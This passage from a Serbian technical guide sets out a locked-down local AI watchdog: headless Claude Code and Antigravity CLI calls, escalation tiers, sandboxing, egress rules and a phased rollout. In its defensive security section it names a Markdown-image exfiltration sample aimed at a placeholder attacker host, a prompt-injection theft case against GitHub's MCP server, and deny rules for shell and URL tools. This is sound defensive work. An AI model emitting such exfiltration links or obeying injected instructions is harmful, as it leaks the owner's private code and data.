Bezbedni i štedljivi bezglavi (headless) CLI pozivi i naučene lekcije
Najvažnija praktična lekcija iz 2026. kod automatizacije claude -p tiče se zastavice --bare:
uvedena u v2.1.81 za skripte, ona preskače CLAUDE.md, MCP i hookove, ali namerno isključuje
OAuth i Keychain prijavu i traži ANTHROPIC
_
API
_
KEY114
. Na ličnoj pretplati bez API ključa
--bare odmah vraća grešku Not logged in137
. Za ličnu OAuth pretplatu koristite --safe-mode
(zvanično potvrdio vođa Claude Code-a Boris Černi u claude-code#38022135), uparen sa
--restricted,
--tools "" i --permission-prompts none (uz obavezno jednokratno suvo testiranje
kombinacije --restricted + --system-prompt-file na vašoj tačnoj verziji CLI-ja)29:
Bash
# 1) Claude Code na ličnoj pretplati (OAuth login, v2.1.293+, Haiku 5.5):
# Bez CLAUDE.md/MCP/hookova, bez ugrađenih alata, bez čuvanja sesije, 1 krug, validiran JSON
unset ANTHROPIC
_
API
_
KEY
export PATH=
"$HOME/.local/bin:$PATH"
timeout --signal=INT --kill-after=10s 60s \
claude -p \
--safe-mode \
--restricted \
--tools "" \
--model haiku \
--effort low \
--max-turns 1 \
--no-session-persistence \
--permission-prompts none \
--disable-slash-commands \
--no-chrome \
--exclude-dynamic-system-prompt-sections \
--system-prompt-file /opt/hubwatch/prompts/triage-static.txt \
--output-format json \
--json-schema "$(cat /opt/hubwatch/schemas/triage.schema.json)" \

=== page 15 ===
< /tmp/sanitized-payload.txt
# (Na Max/Ultra sa aktiviranim 200 Console kreditima: koristite --bare + ANTHROPIC
_
API
_
KEY
100/
# sa te organizacije umesto unset/safe-mode, uz nulti udar na interaktivnu kvotu.)
Za Antigravity CLI (agy) na jednom namenskom sekundarnom Google AI Pro profilu, najpre u
~/.gemini/antigravity-cli/settings.json zaključajte dozvole po pravilu Deny > Ask > Allow ("deny":
["write
_
file(*)"
,
"command(*)"
,
"execute
_
url(*)"
,
"read
_
url(*)"
,
"mcp(*)"]), a zatim ga pozivajte sa
--mode plan --sandbox i procesnim timeout-om30:
Bash
# 2) Antigravity CLI (agy v1.5.15+) isključivo na JEDNOM sekundarnom Pro profilu:
export PATH=
"$HOME/.local/bin:$PATH"
timeout --signal=INT --kill-after=10s 75s \
agy -p "$(cat /tmp/sanitized-payload.txt)" \
--model gemini-4-hydrogen \
--effort low \
--mode plan \
--sandbox \
--output-format json
Šest terenskih lekcija za bezglavo zakazivanje pod launchd na macOS-u iz 2026: (1) launchd ima
prazan PATH — uvek izvezite ~/.local/bin i /opt/homebrew/bin140; (2) za čitanje macOS
Keychain-a posao mora biti korisnički LaunchAgent u prijavljenoj sesiji, ne root
LaunchDaemon140; (3) pri prekidu claude -p šaljite najpre SIGINT (ne odmah SIGTERM) da bi se
krug uredno zatvorio142; (4) ne oslanjajte se samo na --strict-mcp-config jer su zabeleženi
bagovi u kojima CLI ignoriše tu zastavicu (claude-code#10787) — --safe-mode --tools "" je
daleko sigurniji29; (5) ne pokrećite agy unutar agresivnog spoljnog sandbox-a koji blokira njegov
lokalni language server port i Keychain (izaziva greške bind: operation not permitted) i uvek
proveravajte da li je izlaz prazan čak i kada agy vrati status SUCCESS144; (6) u svakom pozivu
držite statički system prompt nepromenjen (--exclude-dynamic-system-prompt-sections) i
grupišite sitne događaje u jedan dnevni/satni poziv radi maksimalnog pogotka prompt-keša29
.
Četvoroslojna politika eskalacije i konkretni pragovi
Svaki zadatak prolazi kroz četiri deterministička signala pre nego što pređe na viši nivo: tip
zadatka, veličina konteksta (u tokenima nakon trimovanja), sigurnost izlaza (confidence +
prolaz Zod validacije) i nivo rizika.
Tip zadatka Nivo izvršenja i Model i napor Očekivani utrošak

=== page 16 ===
okidači (pragovi) (effort) pretplatne kvote
Zdravlje hub-a
(proces, port, disk,
SQLite WAL,
memory_pressure),
kvota upozorenja,
zastarele grane,
otvaranje
Dependabot PR-a,
mehanički drift
STATE.md (npr.
merdžovan PR i
dalje pod „In flight“)
Nivo 0 —
Deterministička
skripta (uvek
lokalno, bez LLM-a)
Nijedan LLM 0
Kratki/srednji CI
padovi (≤12K
tokena posle
trimovanja), sažetak
PR komentara,
klasifikacija zadatka
(veličina S/M/L,
repo, rizik),
pakovanje
konteksta, nacrt
hand-off teksta,
jednostavan jutarnji
brifing (≤10
događaja), brza
/btw pitanja o
lokalnom stanju
Nivo 1 — Lokalni
model (ostaje
lokalno ako Zod
validacija prođe u
≤2 pokušaja,
confidence ≥ 0,75 i
rizik je nizak/srednji)
Qwen3.5-9B
(Q4
_
K
_
M,
llama-server;
think=false za
rutiranje, think=true
uz
max
_
tokens=1200
za CI trijažu)
0 (lokalna struja
~35–52 kWh/god.)9
Složeni/dugački CI
logovi (12K–50K
tokena),
dvosmisleno
rutiranje gde Nivo 1
vrati confidence <
0,75 ili padne Zod
validacija 2x,
semantička provera
Nivo 2 — Jeftini
nivo pretplate
(tvrdi SQLite plafon:
maks. 10–15
poziva/dan, uvek
bez alata, u
grupisanim
pozivima; odbacuje
se ako je 5-satna
Primarno: claude
-p na Haiku 5.5
(low) (medium
samo za ADR
kontradikcije)31;
Sekundarno: agy
-p na Gemini 4
Hydrogen (low) na
1 sekundarnom Pro
Minimalan: 240
poziva/mes. na
Haiku 5.5 ≈
$0,16/mes.
API-ekvivalent
(40x jeftinije od
Opus 5.5; čak 900
teških poziva ≈
$1,44/mes.)9;

=== page 17 ===
kontradikcija
između više
ADR-ova i
STATE.md, složena
jutarnja sinteza (>10
noćnih događaja)
kvota >75%) nalogu30 Hydrogen low
procenjeno
<0,1–0,2% 5-satne
kvote/poziv125
Pisanje/izmene
koda,
refaktorisanje,
duboka
bezbednosna/arhite
ktonska revizija,
teški višefajlovski
bagovi, breaking
major zavisnosti,
svaka odluka sa
visokim rizikom
Nivo 3 — Samo
predlog čoveku
(agent nikada ne
pokreće sam;
isporučuje
spakovan nacrt
prompta i čeka klik)
Preporuka za vaš
ručni pokret:
Sonnet 5.5 / Opus
5.5 (claude) ili
Gemini 4 Neon /
Carbon (agy) sa
predloženim
effort-om
Neto ušteda kvote
— skraćuje
istraživačke
krugove skupih
modela zahvaljujući
spakovanom
kontekstu

=== page 18 ===
Referentna arhitektura, bezbednost, memorija i
evaluacija
Poređenje tri realna pristupa orkestraciji i uklapanje u luka-ai-hub
Za jednog programera na jednom Mac mini-ju postoje tri praktična obrasca orkestracije.
Pristup A (samo .hub/inbox fajlovi + launchd cron skripte) je najprostiji za početak, ali brzo
postaje krhak kada treba garantovati idempotentnost, zakazati ponovni pokušaj posle
privremene greške ili ograničiti dnevni broj eskalacija bez trke (race condition) između fajlova.
Pristup C (GitHub webhook preko Tailscale Funnel + okvir za agente poput n8n, Mastra ili
OpenClaw) donosi trenutno reagovanje u sekundama, ali otvara javni HTTPS ulaz ka vašoj
mašini (što je u sukobu sa vašim zahtevom za loopback/Tailscale-only rad146), zahteva dodatnu
infrastrukturu i i dalje traži periodično prozivanje za oporavak propuštenih webhook-ova147
.
￼

=== page 19 ===
Preporučeni Pristup B (launchd + mali Node 22 radnik + SQLite WAL red + ETag 304
prozivanje + .hub/outbox most) uklapa se direktno u postojeći luka-ai-hub bez ijednog novog
servisa. Umesto javnih webhook-ova, Node 22 poller na 5 minuta šalje uslovne zahteve GitHub
REST API-ju sa zaglavljem If-None-Match (čuvajući ETag po resursu u SQLite-u): GitHub
zvanično ne naplaćuje odgovore 304 Not Modified iz primarnog limita od 5.000 zahteva/sat24
.
Kada dođe nova promena (ili kad upišete zadatak preko HTTP API-ja hub-a ili u .hub/inbox/),
posao se upisuje sa idempotentnim ključem u SQLite WAL tabelu (watchdog_jobs), a radnik ga
bezbedno preuzima kratkom BEGIN IMMEDIATE transakcijom (koja odmah zaključava upis i
sprečava SQLITE
_
BUSY zastoje; u Node 22.13+ to radi čak i ugrađeni node:sqlite ili postojeći
better-sqlite3)25
. Postojeći .hub/inbox i .hub/outbox ostaju spoljni fajl-interfejs (atomski upis
preko .tmp + rename za jutarnji brifing i nacrte), dok se postojeći /btw bočni kanal može
opciono vezati za lokalni 127.0.0.1:11435 za trivijalna pitanja o stanju hub-a ili ostati na Haiku 5.5
low / Hydrogen low za pitanja o živim sesijama.
Sažeti tekstualni tok arhitekture:[Read-only ulazi: GitHub REST ETag 304 + lokalni
repoi/STATE.md + statusLine/agy kvote + .hub/inbox] -> Zona 1 (korisnik hubwatch u srt
Seatbelt + pf zidu): Node 22 Poller & Nivo-0 skripte -> SQLite WAL red (BEGIN IMMEDIATE) &
FTS5 -> llama-server Qwen3.5-9B (BEZ ALATA) -> Zod validacija šeme -> Neizmenljivi dnevnik
(uappnd) -> (samo za retke needs
_
tier2 redove) Zona 2 (Lukin korisnik): Izolovani Nivo-2
posrednik (dnevni limit, bez alata) -> claude -p Haiku 5.5 low ili 1x agy -p Hydrogen low ->
Propose-only izlazi: luka-ai-hub HTTP API / React UI kartica (127.0.0.1 / Tailscale) +
.hub/outbox/MORNING
_
BRIEF.md -> RUČNO ODOBRENJE (Luka) -> Interaktivni claude / agy
(jedini sa pravom upisa u repo).
Tačni pokretni delovi: launchd poslovi, red, tokeni i putanja
izveštavanja
￼

=== page 20 ===
Komponenta launchd servis i
korisnik
Konkretna
konfiguracija i
uloga
Tokeni, opsezi
(scopes) i izlaz
1. Lokalni LLM
server
com.luka.llama-serv
er (LaunchAgent,
RunAtLoad,
KeepAlive)
Sluša isključivo na
127.0.0.1:11435;
učitava
Qwen3.5-9B-Q4
_
K
_
M.gguf sa
--ctx-size 32768
--parallel 1 -ctk
q8
_
0 -ctv q8
_
0
--cache-ram 1024
--flash-attn on
Nema spoljne
tokene ni internet;
fiksiran budžet
~6,8–7,3 GB RAM9
2. Deterministički
poller (Nivo 0)
com.luka.hubwatch.
poll (StartInterval:
300, korisnik
hubwatch)
Node 22 skripta;
uslovni GitHub REST
GET sa
ETag/If-None-Matc
h; proverava hub
/healthz, disk,
SQLite veličinu,
memory_pressure,
statusLine JSON,
zastarele grane i
.hub/inbox/
Fine-Grained PAT
(90 dana) ili GitHub
App (1 h rotirajući
token) ograničen na
„Only select
repositories“ sa
Read-only:
Contents,
Metadata, Pull
requests, Issues,
Actions,
Dependabot
alerts152
3. Lokalni radnik
(Nivo 1)
com.luka.hubwatch.
worker
(LaunchAgent,
KeepAlive, korisnik
hubwatch unutar
srt)
Preuzima poslove iz
SQLite WAL baze
(BEGIN IMMEDIATE
+ lease); trimuje
logove, uklanja
tajne, zove
127.0.0.1:11435 sa
JSON Schema
gramatikom i
validira kroz Zod
Nema GitHub
token, nema CLI
OAuth tokene,
nema shell ni write
alate; upisuje samo
u SQLite tabele
proposals/alerts i
preko lokalnog
HTTP API-ja hub-a
4. Jutarnji brifing i com.luka.hubwatch. Spaja noćne Atomski upis u

=== page 21 ===
čistač brief
(StartCalendarInter
val: 07:15, korisnik
hubwatch)
događaje, otvorene
odluke,
Dependabot
PR-ove, kvote i
predloge za
sređivanje
STATE.md / table
zadataka / ideja
.hub/outbox/mornin
g-brief-YYYY-MM-
DD.md +
osvežavanje Hub UI
kartice
5. Izolovani Nivo-2
posrednik
com.luka.hub.escal
ator (LaunchAgent
pod Lukinim
korisnikom,
StartInterval: 120)
Čita samo redove
needs
_
tier2 iz
SQLite-a, proverava
dnevni limit
(10–15/dan) i
5-satnu kvotu
(<75%), poziva
bezalatni claude -p
ili 1x agy -p nad
očišćenim tekstom
Jedini proces sa
pristupom
Keychain-u / CLI
prijavi; rezultat
vraća u SQLite tek
posle Zod validacije
6. Izveštavanje i
alarmi
luka-ai-hub React
UI (127.0.0.1 +
Tailscale) + lokalni
macOS notification
P1 (odmah): pao
main CI, kvota
>85%,
disk/memorija
crveno, hub pao ->
notifikacija. P2
(odluke): jutarnji
brifing + UI kartica
(Odobri/Izmeni/Od
baci). P3 (tihi log):
samo u bazi
Nikakve
automatske poruke
ka GitHub-u, mejlu
ili četu bez vašeg
odobrenja
Okviri i MCP serveri: šta preuzeti, a šta odbaciti
Alat / obrazac (stanje u
2026)
Presuda Ocena održavanja,
bezbednosti i stvarne
dodate vrednosti
OpenClaw (ranije
Clawdbot/Moltbot)
IZBEGAVATI Izrazito loš bezbednosni
bilans u 2026: 543 praćena

=== page 22 ===
CVE-a do septembra 2026
(uključujući CVSS 9.9
CVE-2026-32922, 1-klik
WebSocket RCE
CVE-2026-25253, „Claw
Chain“ bekstvo iz
sandboksa
CVE-2026-44112–44118 i
1.400+ zlonamernih veština
na ClawHub-u)21
. Uz to
zabranjen za Claude
pretplate od 4. aprila
2026156
.
GitHub MCP Server i
mcp-server-git
IZBEGAVATI za čuvara Iako zvanični GitHub MCP
ima --read-only režim157
,
Invariant Labs je (maj 2025)
dokazao strukturnu krađu
privatnih repoa preko
prompt injection-a u
javnom Issue-u22
, a
desetine MCP definicija
alata troše dragoceni
kontekst 9B modela158
. Čak
je i mcp-server-git imao
RCE preko .git/config
hookova na git
_
status do
verzije v2.6.0 (oktobar
2026)160
. Vaš deterministički
fetch u Node 22 je
bezbedniji i brži.
LangGraph / CrewAI / n8n
/ Mastra
PRETERANO Teški okviri za složene
višeagentne grafove koji
uvode Python okruženje ili
suvišne apstrakcije161
.
(Mastra je jedini zreo
TypeScript okvir sa
suspend/resume
odobravanjem161
, ali u
vašem postojećem Node 22

=== page 23 ===
+ Hono + SQLite hub-u
300–500 linija čistog koda
je lakše za debagovanje.)
Anthropic Sandbox
Runtime
(@anthropic-ai/sandbox-r
untime, CLI srt)
PREUZETI Objavljen 24. oktobra 2026.
(Apache 2.0, Beta Research
Preview); koristi nativni
macOS Seatbelt
(sandbox-exec) i lokalne
HTTP/SOCKS5 proksije bez
VM/Docker RAM
opterećenja; radi kao CLI i
TypeScript biblioteka163
.
Apple container CLI
(v1.0+, macOS 26)
PRESKOČITI za čuvara Odličan VM-po-kontejneru
alat za pokretanje
nepoverljivog Linux koda
(jun 2026, Apache 2.0), ali
ne pristupa Metal GPU-u i
memorija oslobođena u
VM-u se samo delimično
vraća macOS-u (ballooning
ograničen) — bespotreban
trošak RAM-a na 16 GB
kada čuvar uopšte ne
pokreće kod166
.
Zod + SQLite WAL +
SQLite FTS5
PREUZETI Već postoje u vašem
ekosistemu; nulta spoljna
infrastruktura, stroga
validacija tipova i
sub-milisekundna
pretraga151
.
Lagana memorija bez vektorske baze i pragmatično sprovođenje
propose-only zaštite
Za vašu današnju količinu podataka vektorska baza nije potrebna — držanje čak i malog
embedding modela uz Qwen3.5-9B na 16 GB troši 0,3–1 GB RAM-a bez merljive koristi98
.
Koristite tri jednostavna sloja: (1) obične fajlove repozitorijuma kao izvor istine (STATE.md,
docs/adr/, docs/ideas/, lekcije, tabla zadataka — potpuno čitljivi i verzionisani u Git-u)171; (2)
SQLite tabele stanja + kratki kotrljajući sažetak poslednjih 7 dana (~1.200–1.500 tokena,
obnavljan jednom noću) uključujući vaše odluke o predlozima (approved/rejected); i (3)

=== page 24 ===
ugrađeni SQLite FTS5 (BM25). Nezavisni testovi memorije agenata iz 2026. (BrainDB,
slowbench) pokazuju da običan SQLite FTS5 pretražuje 4.300+ zapisa za <1–28 ms (naspram
25–750 ms kod vektorskih motora) i postiže jednaku ili bolju tačnost od hibridne vektorske
pretrage na tehničkim beleškama, imenima fajlova i šiframa grešaka23
. Tek kada korpus pređe
5.000–10.000 zapisa ili kada na ličnom testu vidite da FTS5 promašuje >15–20% traženih
odluka zbog sinonima bez zajedničkih ključnih reči, dodajte lokalnu ekstenziju sqlite-vec unutar
istog SQLite fajla (koja uz FTS5 pokriva do ~100.000 unosa bez zasebnog servera)23
.
Da bi režim propose-only i zaštita od prompt injection-a bili sprovedeni sistemom umesto
nadom da će 9B model biti poslušan, presečite treći krak „Smrtonosnog trojca“ (privatni
podaci + nepoverljivi ulaz + spoljna komunikacija/akcija174) kroz sedam tvrdih slojeva:
1.
Zaseban neprivilegovani macOS korisnik (hubwatch): Radi bez admin prava, sa
isključivo read-only pristupom lokalnim klonovima repozitorijuma i bez ikakvog pristupa
vašim ~/.ssh,
~/.gitconfig, Keychain-u,
~/.claude ili ~/.gemini direktorijumima.
2.
Read-only GitHub token uz svest o zamci javnih repozitorijuma: Token ograničen na
„Only select repositories“ sa isključivo Read-only dozvolama drži samo vaš
deterministički GET poller. Kritičan detalj (github/community#180063, 2025–2026):
GitHub dopušta da čak i Issues: Read-only Fine-Grained PAT ili App token kreira javne
Issue-ove i komentare na javnim repozitorijumima176
. Zato LLM nikada ne sme da vidi
token niti da poziva gh ili GitHub API.
3.
Nula alata za LLM (Action-Selector / Dual-LLM obrazac177): Model nema shell, filesystem
ni mrežni alat. Deterministički TypeScript kod prikuplja i rediguje tajne, uokviruje spoljni
tekst jasnim oznakama (<untrusted
_pr
_
comment>), traži isključivo JSON po fiksnoj šemi
sa zatvorenim enum-ima (repo, severity, recommended
_
agent, recommended
_
effort) i
odbacuje svaki izlaz koji ne prođe Zod.
4.
Anthropic srt sandboks — uz obavezan denyRead: Umotajte lokalnog radnika u srt
(macOS Seatbelt + lokalni proksi)27
. Obavezna ispravka podrazumevanih pravila: dok
srt podrazumevano blokira upise i mrežu, čitanje fajlova je podrazumevano
OTVORENO svuda27
. U srt-settings.json eksplicitno dodajte denyRead za sve van
namenskog hubwatch direktorijuma i dozvolite samo 127.0.0.1 (odnosno api.github.com
za poller).
5.
Mrežni izlazni zid (pf anchor) po UID-u: Dodajte /etc/pf.anchors/hubwatch učitan kroz
/Library/LaunchDaemons (nikako u /etc/pf.conf, koji macOS nadogradnje prepisuju26) tako
da kernel odbija svaku odlaznu vezu UID-a hubwatch osim lo0 i api.github.com. Ovo štiti i
od eventualnih bekstava iz korisničkog sandboksa (kakav je bio Beltdown u Claude
Code-u pre verzije v2.1.247179).
6.
Zaštita od eksfiltracije u React UI-ju hub-a: Ubrizgani PR komentar može navesti LLM
da u tekst predloga ubaci Markdown sliku ![](https://napadac.tld/x?s=
...). U Hub UI kartici
predloga zabranite učitavanje spoljnih slika (strogi CSP img-src 'self' i čist tekst ili
sanitizovan Markdown bez udaljenih slika/automatskih linkova).
7.
Revizioni dnevnik otporan na brisanje i prekidač (kill switch): Neka hubwatch šalje
revizione JSONL zapise (ulazni heš, očišćeni prompt, sirovi JSON, Zod status, eskalacije)
na fajl čiji je vlasnik vaš Luka nalog (ne hubwatch) zaštićen zastavicom chflags uappnd

=== page 25 ===
(tako da proces hubwatch nema POSIX pravo ni da ga skrati ni da skine zastavicu28).
Prekidač za trenutno gašenje čine fajl-zastavica .hub/STOP
_
AGENT (dugme u Hub UI koje
radnik proverava pre svakog koraka), launchctl bootout komanda i tvrdi dnevni limit
eskalacija u SQLite-u.
Lična evaluacija: mali zlatni skup, zamor od alarma i merenje uštede
kvota
Pre nego što agentu dopustite da vam šalje aktivne predloge, za jedno popodne sastavite
zlatni test-skup od 45–50 stvarnih primera iz vaše istorije: 15 prošlih CI padova (označenih
kao flake, stvarni pad testa ili problem konfiguracije), 10 PR-ova i Dependabot niti (blokira vs.
informativno vs. bezbedno), 10 snimaka STATE.md / table zadataka (5 sa stvarnim odstupanjem
i 5 čistih kontrola), 15 prošlih zadataka za rutiranje (sa modelom/naporom koji je na kraju zaista
bio potreban) i 5–10 sintetičkih prompt injection napada sakrivenih u PR komentarima.
Ciljne metrike tokom 7-dnevnog shadow režima (gde agent beleži odluke bez prekidanja vašeg
rada) su: preciznost P1 uzbuna ≥80–85% uz odziv (recall) ≥90% na stvarnim blokadama
(main crven, kvota >85%), 0% probijanja Zod šeme na injection testovima i pozitivna neto
ušteda kvota. Sve što nije stvarni P1 sliva se u jedan jutarnji brifing uz 12-satni cooldown po
istom događaju, čime sprečavate zamor od obaveštenja (istraživanja odobravanja kod agenata
pokazuju oštar pad ljudske pažnje pod čestom bukom174). Neto efekat merite u odnosu na nultu
osnovu („ne raditi ništa“): ako lokalni sažeci i spakovan kontekst ne skraćuju vaše skupe
Opus/Neon sesije više nego što Nivo-2 eskalacije i vaše vreme provere koštaju, ugasite taj LLM
korak i ostavite čistu skriptu.
Realna isplativost: gde obična skripta ili GitHub Action
pobeđuju svaki model
Najveća zamka kod lokalnih 24/7 agenata je pokušaj da LLM rešava probleme koje
deterministički kod rešava brže, 100% tačno i bez ikakvog rizika od halucinacija181
. Poštena
podela posla za luka-ai-hub izgleda ovako:
Kategorija Konkretni zadaci za
luka-ai-hub
Zašto (realna ocena na 16
GB M6)
Gde skripta, launchd ili
GitHub Action POBEĐUJU
svaki LLM (ne praviti
agenta!)
Zdravlje hub-a (proces,
port, disk, SQLite veličina,
memory_pressure);
praćenje kvota (statusLine
JSON, agy usage --json);
detekcija zastarelih grana
(>N dana bez komita);
detekcija da je PR iz „In
flight“ u STATE.md već
100% deterministički, 0
halucinacija, izvršava se za
milisekunde, nula troška
kvota i nula napadačke
površine za prompt
injection.

=== page 26 ===
merdžovan ili zatvoren;
osnovno etiketiranje
Dependabot patch/minor
vs. major nadogradnji
(GitHub Action na
pull
_
request sa
permissions: contents:
read183); determinističko
izvlačenje grešaka
(grep/parser za poslednjih
150 linija palog testa).
Šta mali lokalni model
(Qwen3.5-9B) pouzdano
radi DOBRO
Sažimanje već skraćenih CI
padova (<12K tokena) u 3
tačke (uzrok, fajl, verovatno
flake vs. pravi pad);
grupisanje i sažimanje
noćnih PR komentara u
kratki jutarnji brifing; prva
gruba klasifikacija zadatka
(veličina S/M/L, koji repo, da
li ide u claude ili agy i na koji
effort); izrada početnog
strukturisanog hand-off
nacrta od datih fajlova;
detekcija očiglednih
duplikata u docs/ideas/ i listi
zadataka.
Upravo su ovo zadaci gde je
odgovor već prisutan u
ulaznom tekstu, a M6 brzi
prefill (742 tok/s37) i
gramatički JSON Schema
drže latenciju na ~10–20 s
uz nultu potrošnju
pretplatne kvote.
Šta 9B lokalni model radi
LOŠE (ne oslanjati se na
njega)
Višefajlovsko razumevanje
složenog koda i suptilnih
bagova (0,5% na
Terminal-Bench 4.085);
pronalaženje skrivenih
arhitektonskih kontradikcija
rasutih preko 20+ fajlova;
procena stvarnog
bezbednosnog uticaja
breaking zavisnosti;
odbrana od prompt
injection-a na nivou
prompta (74% stopa
U ovim slučajevima lokalni
model troši vaše vreme
lažnim predlozima — bolje
je proslediti zadatak na Nivo
2 (Haiku 5.5 low/medium) ili
direktno predložiti vama
ručni Nivo 3
(Sonnet/Opus/Neon).

=== page 27 ===
uspeha napada na
otvorenim modelima100);
tačna ekstrakcija polja iz
vrlo neurednih logova bez
prethodnog čišćenja
(IFStruct i LLMStructBench
pokazuju da semantičke
greške ostaju i kad je JSON
sintaksno ispravan94).
Fazna implementacija u 4 koraka
Svaki korak je projektovan za 1–2 dana rada, počinje od najbezbednijeg read-only čuvara bez
ikakvog LLM-a i ima jasan prag za zaustavljanje.
Faza 1 (1–2 dana): Bezglavi Mac mini i deterministički čuvar (Nivo 0,
bez LLM-a)
1.
Podesite Mac mini M6 za 24/7 rad bez monitora: sudo pmset -a sleep 0 autorestart 1
womp 1 restartfreeze 1, uključite SSH i Tailscale, odlučite za FileVault (isključen za potpuno
automatski povratak posle nestanka struje uz fizičku sigurnost doma, ili uključen uz sudo
fdesetup authrestart za planirane restarte i svesno ručno otključavanje pri nestanku
struje) i proverite oporavak jednim nenadziranim sudo reboot testom185
.
2.
Preselite luka-ai-hub (Node 22 + Hono + SQLite WAL) pod launchd, vezan isključivo za
127.0.0.1 i dostupan preko Tailscale-a.
3.
Kreirajte read-only GitHub Fine-Grained PAT (90 dana) ili privatnu GitHub App
ograničenu na vaše repoe i dodajte statusLine skriptu za Claude Code koja pasivno
zapisuje rate
_
limits u lokalni JSON123
.
4.
Podignite 5-minutni launchd Node 22 poller (ETag 304) koji nadgleda CI, otvorene
PR-ove, Dependabot, zastarele grane, zdravlje hub-a, disk/RAM, kvote (>80%) i
mehanička neslaganja STATE.md sa merdžovanim PR-ovima, i ispisuje ih na kartici u Hub
UI.
Stani ovde ako: Već ovaj deterministički čuvar uklanja >80% trenja u vašem dnevnom toku i ne
osećate stvarnu potrebu za LLM sažimanjem ili rutiranjem — dobili ste najpouzdaniji mogući
nadzor sa nula utrošenih tokena i ~3–4 W potrošnje.
Faza 2 (1–2 dana): Lokalni llama-server (Qwen3.5-9B) za CI trijažu i
jutarnji brifing (Nivo 1)
1.
Instalirajte llama.cpp v1.0+ (brew install llama.cpp), preuzmite Qwen3.5-9B-Q4
_
K
_
M.gguf
(zabeležite SHA-256) i podignite com.luka.llama-server na 127.0.0.1:11435 sa --ctx-size
32768 --parallel 1 -ctk q8
_
0 -ctv q8
_
0 --cache-ram 1024 --flash-attn on.
2.
Nadgledajte memory_pressure, vm.swapusage i brzinu (tok/s) tokom 24 sata dok
istovremeno radite svoje uobičajene claude i agy sesije.
3.
Napravite neprivilegovanog korisnika hubwatch, pokrenite lokalnog Node 22 radnika
unutar srt (sa eksplicitnim denyRead i allowedDomains: ["127.0.0.1"]) uz pf izlazno pravilo,

=== page 28 ===
Zod validaciju, CSP zabranu spoljnih slika u Hub UI i Luka-owned chflags uappnd revizioni
dnevnik26
.
4. Uključite samo dve niskorizične Nivo-1 funkcije: sažimanje trimovanih palih CI logova i
jutarnji MORNING
_
BRIEF.md u .hub/outbox/ u 07:15.
Stani ovde ako: memory_pressure redovno prelazi u žutu/crvenu zonu ili swap pređe ~500 MB
(prvo probajte lakši Qwen3.5-4B [~3,8 GB]; ako ni to ne pomaže, 16 GB je pretesno za vaš
paralelni rad), ili ako lokalni CI sažeci greše na >25% vaših stvarnih padova.
Faza 3 (1–2 dana): Prvi prolaz rutera u shadow režimu i lični benčmark
1.
Napravite zlatni skup od 45–50 istorijskih primera (uključujući 5–10 prompt injection
uzoraka) i izmerite Qwen3.5-9B lokalno (think=false naspram ograničenog think=true).
2.
Dodajte lokalni ruter koji za svaki zadatak iz .hub/inbox ili Hub UI-ja deterministički izvuče
kontekst (git diff --stat, FTS5 pogotke iz ADR-ova i lekcija), predloži agenta/model/effort i
nacrt hand-off prompta — ali prvih 7 dana radi isključivo u shadow režimu (beleži
predloge u SQLite bez iskakanja).
3.
Na kraju nedelje uporedite predloge rutera sa svojim stvarnim izborima i izračunajte
preciznost, lažne uzbune i procenjenu uštedu kvota.
Stani ovde ako: Preciznost rutiranja ostane ispod 70%, ako ruter često potcenjuje teške
zadatke (pa ih ionako ponavljate na skupljem modelu), ili ako ignorišete njegove nacrte jer vam
je brže da prompt napišete sami.
Faza 4 (1–2 dana): Izolovana Nivo-2 eskalacija i aktivno odobravanje u
Hub UI
1.
Podignite odvojeni Nivo-2 posrednik (com.luka.hub.escalator) pod vašim nalogom sa
tvrdim SQLite dnevnim plafonom (počnite sa maks. 10 eskalacija/dan i blokadom kada je
5-satna kvota >75%).
2.
Povežite Claude Haiku 5.5 (--effort low) kao primarni Nivo-2 kanal (claude -p
--safe-mode --restricted --tools ""
, ili --bare sa uključenim Console kreditima na
Max/Ultra).
3. Samo ako zatreba druga rezerva, dodajte jedan sekundarni Google AI Pro nalog za agy
-p --model gemini-4-hydrogen --effort low --mode plan (sa ugašenom telemetrijom i
strogom zabranom rotacije naloga).
4.
Aktivirajte dugmad Odobri / Izmeni / Odbaci u Hub UI-ju za predloge rutiranja i
sređivanja STATE.md, i proverite da prekidač .hub/STOP
_
AGENT trenutno zaustavlja sve
poslove.
Stani ovde (i ugasi Nivo 2) ako: Posle 14 dana Nivo-2 pozivi troše >5% vaše nedeljne kvote ili
bilo koji provajder vrati upozorenje/429 blokadu — u tom slučaju zadržite Faze 1–3 koje rade
100% lokalno.
Rizici, uslovi korišćenja, modovi otkaza, novine u 2026.
i nepoznanice
Uslovi korišćenja (ToS) za nenadziranu automatizaciju potrošačkih
pretplata (6. decembar 2026)

=== page 29 ===
Pravna i tehnička pravila za potrošačke CLI pretplate drastično su se zaostrila i razjasnila tokom
2026, ali linije rizika nisu iste kod oba provajdera:
●
Anthropic (Claude Code na ličnoj pretplati): Pozivanje zvaničnog, neizmenjenog
claude -p CLI-ja na sopstvenom računaru za lične skripte i umerenu automatizaciju
trenutno je dozvoljeno (izuzetak u Consumer Terms za zvanične proizvode; potvrdio i
Boris Černi na X-u188). Planirano razdvajanje naplate od 15. juna 2026. koje bi claude -p i
Agent SDK premestilo u zaseban mesečni kredit pauzirano je na sam dan stupanja na
snagu („For now, nothing has changed“), uz obećanje najave pre bilo kakve buduće
promene156
. Nasuprot tome, strogo je zabranjeno i aktivno blokirano od 4. aprila
2026. izvlačenje OAuth tokena (ili claude setup-token) radi ubacivanja u tuđe alate ili
proksije (npr. OpenClaw)156
. Dugoročni rizik je jasan: Anthropic i dalje zahteva „uobičajenu
individualnu upotrebu“193
, revidira pauzirani plan i najavljuje da će --bare (koji zahteva API
ključ) postati podrazumevani režim za -p136
. Zato Nivo 2 na Pro planu držite minimalnim
(5–10 poziva/dan), a ako ste na Max/Ultra, iskoristite uključene 200 Console API
100/
kredite32
. Ažurirana Anthropic Usage Policy (objavljena 8. oktobra, na snazi od 12.
novembra 2026) bavi se obmanama, oružjem, nadzorom i fizičkim hardverom i ne
ograničava lični read-only nadzor koda194
.
●
Google Antigravity (agy CLI na Google AI Pro): Nakon talasa blokada celih Google
naloga u novembru, Google je 30. novembra / 1. decembra 2026. izmenio član 6
Additional Terms i FAQ1
. Dve velike dobre vesti su verifikovane: prvo, kršenje pravila
Antigravity-ja sada vodi samo do suspenzije pristupa Antigravity-ju uz pravo žalbe,
bez uticaja na širi Google nalog (Gmail, Drive, Photos) (iako opšti Google anti-fraud
mehanizmi i dalje mogu zaključati nalog nezavisno od Antigravity pravila1); drugo, član 6 i
FAQ sada eksplicitno dozvoljavaju neizmenjeni agy -p u ličnim skriptama, zakazanim
poslovima ili kao podagent iz drugog okruženja, pod uslovom da se agy ne pretvara u
sirovi model-proksi1
